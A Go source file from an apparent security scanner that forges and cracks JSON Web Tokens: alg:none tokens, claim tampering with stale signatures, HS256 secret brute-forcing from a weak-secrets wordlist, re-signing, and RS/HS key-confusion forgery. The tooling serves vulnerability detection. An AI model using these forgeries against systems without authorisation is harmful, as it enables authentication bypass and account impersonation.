package checks

import (
	"bufio"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	_ "embed"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"errors"
	"math/big"
	"strings"
)

// This file contains a hand-rolled JWT codec plus forgery and HS256
// crack/sign helpers. It is intentionally NOT built on a validating JWT
// library: the detector must be able to emit deliberately-malformed tokens
// (alg:none, tampered claims with a stale signature, resigned-with-cracked-key)
// that a conformant library would refuse to produce. All functions here are
// pure: no network, no logging, no global state beyond the embedded wordlist.

//go:embed jwt_weak_secrets.txt
var weakSecretsFile string

// defaultWeakSecrets is the curated list of weak/default HMAC secrets parsed
// from the embedded jwt_weak_secrets.txt (one per line, blank and '#' comment
// lines skipped).
var defaultWeakSecrets = parseWeakSecrets(weakSecretsFile)

func parseWeakSecrets(contents string) []string {
	var out []string
	sc := bufio.NewScanner(strings.NewReader(contents))
	for sc.Scan() {
		line := strings.TrimRight(sc.Text(), "\r")
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	return out
}

// jwt is a parsed, mutable view of a JSON Web Token. The *Seg fields hold the
// original literal base64url segments (so signatures can be reproduced byte for
// byte), while header and payload hold the decoded JSON claim maps.
type jwt struct {
	headerSeg  string
	payloadSeg string
	sigSeg     string
	header     map[string]any
	payload    map[string]any
}

// b64urlEncode encodes b as unpadded base64url (RawURLEncoding).
func b64urlEncode(b []byte) string {
	return base64.RawURLEncoding.EncodeToString(b)
}

// b64urlDecode decodes an unpadded base64url string (RawURLEncoding).
func b64urlDecode(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(s)
}

// parseJWT splits token on '.', requires exactly three segments, and
// base64url-decodes the header and payload segments into JSON maps. It returns
// an error for a wrong segment count, non-base64url segments, or non-JSON
// header/payload.
func parseJWT(token string) (*jwt, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil, errors.New("jwt: token does not have exactly 3 segments")
	}
	headerBytes, err := b64urlDecode(parts[0])
	if err != nil {
		return nil, errors.New("jwt: header is not valid base64url")
	}
	payloadBytes, err := b64urlDecode(parts[1])
	if err != nil {
		return nil, errors.New("jwt: payload is not valid base64url")
	}
	var header map[string]any
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return nil, errors.New("jwt: header is not a JSON object")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return nil, errors.New("jwt: payload is not a JSON object")
	}
	return &jwt{
		headerSeg:  parts[0],
		payloadSeg: parts[1],
		sigSeg:     parts[2],
		header:     header,
		payload:    payload,
	}, nil
}

// IsJWT reports whether s looks like a JWT (three '.'-separated segments whose
// header decodes to a JSON object with an "alg" key). It is a one-line exported
// wrapper over the unexported isJWT so callers outside this package (the agent's
// test_jwt tool) can shape-test a credential before building a TokenLocation.
func IsJWT(s string) bool { return isJWT(s) }

// isJWT reports whether s looks like a JWT: three '.'-separated segments whose
// header segment decodes to a JSON object containing an "alg" key.
func isJWT(s string) bool {
	parts := strings.Split(s, ".")
	if len(parts) != 3 {
		return false
	}
	headerBytes, err := b64urlDecode(parts[0])
	if err != nil {
		return false
	}
	var header map[string]any
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return false
	}
	_, ok := header["alg"]
	return ok
}

// forgeAlgNone returns one token per alg-none spelling (none, None, NONE). Each
// token re-encodes the header with "alg" set to that spelling (preserving "typ"
// if present), keeps the original payload segment, and has an empty signature
// segment (the token ends with a trailing '.'). These probe servers that honor
// the "none" algorithm and accept unsigned tokens.
func (t *jwt) forgeAlgNone() []string {
	spellings := []string{"none", "None", "NONE"}
	out := make([]string, 0, len(spellings))
	for _, alg := range spellings {
		hdr := map[string]any{"alg": alg}
		if typ, ok := t.header["typ"]; ok {
			hdr["typ"] = typ
		}
		encHeader, _ := json.Marshal(hdr)
		headerSeg := b64urlEncode(encHeader)
		out = append(out, headerSeg+"."+t.payloadSeg+".")
	}
	return out
}

// forgeClaimKeepSig decodes the payload, applies edits, re-encodes the payload,
// and returns a token that keeps the ORIGINAL header and signature segments.
// The signature is therefore stale — this probes servers that fail to verify
// the signature against the (now tampered) payload.
func (t *jwt) forgeClaimKeepSig(edits map[string]any) (string, error) {
	payloadBytes, err := b64urlDecode(t.payloadSeg)
	if err != nil {
		return "", errors.New("jwt: payload is not valid base64url")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return "", errors.New("jwt: payload is not a JSON object")
	}
	for k, v := range edits {
		payload[k] = v
	}
	encPayload, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return t.headerSeg + "." + b64urlEncode(encPayload) + "." + t.sigSeg, nil
}

// crackHS256 brute-forces the HMAC secret from the supplied candidate list. It
// applies only when the header alg is HS256. A candidate matches when
// signHS256 over the original header/payload segments reproduces the original
// signature segment.
func (t *jwt) crackHS256(secrets []string) (secret string, ok bool) {
	if alg, _ := t.header["alg"].(string); alg != "HS256" {
		return "", false
	}
	for _, s := range secrets {
		if sigSegOf(signHS256(t.headerSeg, t.payloadSeg, s)) == t.sigSeg {
			return s, true
		}
	}
	return "", false
}

// forgeHS256Resign produces a new HS256 token signed with secret. If the
// original header already uses HS256, its header segment is reused verbatim;
// otherwise a fresh {"alg":"HS256","typ":"JWT"} header is crafted. The payload
// is the original claims with edits applied.
func (t *jwt) forgeHS256Resign(secret string, edits map[string]any) (string, error) {
	var headerSeg string
	if alg, _ := t.header["alg"].(string); alg == "HS256" {
		headerSeg = t.headerSeg
	} else {
		encHeader, err := json.Marshal(map[string]any{"alg": "HS256", "typ": "JWT"})
		if err != nil {
			return "", err
		}
		headerSeg = b64urlEncode(encHeader)
	}

	payloadBytes, err := b64urlDecode(t.payloadSeg)
	if err != nil {
		return "", errors.New("jwt: payload is not valid base64url")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return "", errors.New("jwt: payload is not a JSON object")
	}
	for k, v := range edits {
		payload[k] = v
	}
	encPayload, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return signHS256(headerSeg, b64urlEncode(encPayload), secret), nil
}

// signHS256 returns headerSeg.payloadSeg.sig where sig is the unpadded
// base64url of HMAC-SHA256(secret, headerSeg+"."+payloadSeg). The signing input
// is the literal segment strings, never a re-marshalled header, so the output
// is byte-for-byte reproducible.
func signHS256(headerSeg, payloadSeg, secret string) string {
	return signHS256Bytes(headerSeg, payloadSeg, []byte(secret))
}

// signHS256Bytes is signHS256 over raw key bytes rather than a passphrase. Key
// bytes (not a string secret) are what the key-confusion and kid-injection
// forgeries sign with: an empty file read, the bytes of a static asset, or a
// public-key PEM.
func signHS256Bytes(headerSeg, payloadSeg string, key []byte) string {
	mac := hmac.New(sha256.New, key)
	mac.Write([]byte(headerSeg + "." + payloadSeg))
	sig := b64urlEncode(mac.Sum(nil))
	return headerSeg + "." + payloadSeg + "." + sig
}

// forgeHS256WithKey builds an HS256 token from the original claims (with edits
// applied), signed with the raw key bytes. The header is a copy of the original
// header with headerEdits applied and "alg" forced to HS256, so key-selection
// material the verifier reads (a "kid") survives the algorithm switch and the
// token still looks like the target's own. It is the shared builder of the
// key-confusion forgery (header unchanged apart from alg, key = the public key)
// and the kid-injection forgery (header carries the injected kid).
func (t *jwt) forgeHS256WithKey(headerEdits, edits map[string]any, key []byte) (string, error) {
	header := make(map[string]any, len(t.header)+len(headerEdits)+1)
	for k, v := range t.header {
		header[k] = v
	}
	for k, v := range headerEdits {
		header[k] = v
	}
	header["alg"] = "HS256"
	encHeader, err := json.Marshal(header)
	if err != nil {
		return "", err
	}

	payloadBytes, err := b64urlDecode(t.payloadSeg)
	if err != nil {
		return "", errors.New("jwt: payload is not valid base64url")
	}
	var payload map[string]any
	if err := json.Unmarshal(payloadBytes, &payload); err != nil {
		return "", errors.New("jwt: payload is not a JSON object")
	}
	for k, v := range edits {
		payload[k] = v
	}
	encPayload, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return signHS256Bytes(b64urlEncode(encHeader), b64urlEncode(encPayload), key), nil
}

// isAsymmetricAlg reports whether alg names an asymmetric signature algorithm
// (RS*, PS* or ES*). Only those verifiers hold a PUBLIC key, which is what makes
// the HS256 key-confusion forgery possible; an HS256 token has no public key to
// confuse it with.
func isAsymmetricAlg(alg string) bool {
	for _, prefix := range []string{"RS", "PS", "ES"} {
		if strings.HasPrefix(alg, prefix) {
			return true
		}
	}
	return false
}

// rsaPublicKeyPEM rebuilds the PEM encoding (PKIX/SPKI DER in a "PUBLIC KEY"
// block) of the RSA key described by the base64url JWK members n (modulus) and e
// (exponent). A verifier that mistakes its public key for a shared secret and
// normalizes it the same canonical way (PEM bytes as-is) computes the same HMAC
// over these bytes, which is what the key-confusion forgery exploits. Verifiers
// that key on other normalizations (raw DER, headerless base64, CRLF variants)
// are not attempted; those shapes stay a concern, not a finding.
func rsaPublicKeyPEM(nB64, eB64 string) ([]byte, error) {
	nRaw, err := b64urlDecode(nB64)
	if err != nil {
		return nil, errors.New("jwk: n is not valid base64url")
	}
	eRaw, err := b64urlDecode(eB64)
	if err != nil {
		return nil, errors.New("jwk: e is not valid base64url")
	}
	if len(nRaw) == 0 || len(eRaw) == 0 || len(eRaw) > 8 {
		return nil, errors.New("jwk: n/e are not a usable RSA public key")
	}
	e := int(new(big.Int).SetBytes(eRaw).Int64())
	if e < 3 {
		return nil, errors.New("jwk: e is not a usable RSA exponent")
	}
	der, err := x509.MarshalPKIXPublicKey(&rsa.PublicKey{N: new(big.Int).SetBytes(nRaw), E: e})
	if err != nil {
		return nil, err
	}
	return pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der}), nil
}

// sigSegOf returns the signature (third) segment of a signed token.
func sigSegOf(token string) string {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return ""
	}
	return parts[2]
}
